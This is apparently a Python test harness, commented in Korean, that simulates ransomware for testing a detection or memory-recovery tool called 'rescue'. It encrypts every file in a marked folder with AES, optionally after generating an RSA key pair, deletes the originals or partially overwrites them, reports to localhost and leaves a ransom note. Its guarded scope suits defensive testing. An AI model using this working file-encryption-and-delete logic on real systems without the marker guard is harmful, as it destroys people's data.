"""시험 전용 가짜 랜섬웨어 — RESCUE-TEST-ONLY 표식 파일이 있는 폴더에서만 움직임

WannaCry 처럼: 먼저 이 기계용 RSA-2048 키 쌍을 만들고 (개인키는 DER 로 메모리에) · 둘러본 뒤 ·
폴더의 파일을 AES-256-CBC (파일마다 IV 를 앞에) 로 잠그고 .locked 를 붙인 뒤 원본을 지우고 몸값 글을 남김.
열쇠는 메모리에만 둠 (rescue 의 감시가 멈추고 뜬 메모리에서 찾아내는지 시험). 파일마다 잠깐 쉼.
  fake_ransom.py <폴더> [포트] [--no-rsa] [--part]   --no-rsa: 키 쌍 없이 바로 잠금 (AES 만) · --part: 앞 4 KB 만 제자리에서 잠금 (LockBit 꼴)
"""
import os
import socket
import sys
import time

from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

args = [a for a in sys.argv[1:] if not a.startswith('--')]
root, port = args[0], int(args[1]) if len(args) > 1 else 0
if not os.path.exists(os.path.join(root, 'RESCUE-TEST-ONLY')):
    sys.exit('표식이 없는 폴더는 건드리지 않음')
conn = socket.create_connection(('127.0.0.1', port)) if port else None      # 통신 흉내
if '--no-rsa' not in sys.argv:
    from Crypto.PublicKey import RSA
    pair = RSA.generate(2048)
    held = pair.export_key('DER')              # 개인키가 메모리에 (CryptoAPI 의 PRIVATEKEYBLOB 처럼)
    time.sleep(2.5)                            # 둘러봄 (드라이브 · 공유 폴더 찾기)
key = os.urandom(32)
handle = AES.new(key, AES.MODE_ECB)          # 키 핸들을 끝까지 쥠 (CryptoAPI 의 HCRYPTKEY 처럼)
for d, dirs, names in os.walk(root):
    dirs.sort()
    for n in sorted(names):
        if n == 'RESCUE-TEST-ONLY' or n.endswith('.locked'):
            continue
        p = os.path.join(d, n)
        with open(p, 'rb') as h:
            b = h.read()
        iv = os.urandom(16)
        if '--part' in sys.argv:                   # 앞 4 KB 만 (AES-CTR · 길이 그대로) 덮어쓰고 이름을 바꿈
            with open(p, 'r+b') as h:
                h.write(AES.new(key, AES.MODE_CTR, nonce=iv[:8]).encrypt(b[:4096]))
            os.rename(p, p + '.locked')
        else:
            with open(p + '.locked', 'wb') as h:
                h.write(iv + AES.new(key, AES.MODE_CBC, iv).encrypt(pad(b, 16)))
            os.remove(p)
        if conn:
            conn.sendall(b'done ' + n.encode() + b'\n')
        time.sleep(0.15)
with open(os.path.join(root, 'READ_ME_TO_DECRYPT.txt'), 'w') as h:
    h.write('All your files have been encrypted. (시험용 가짜)\n')
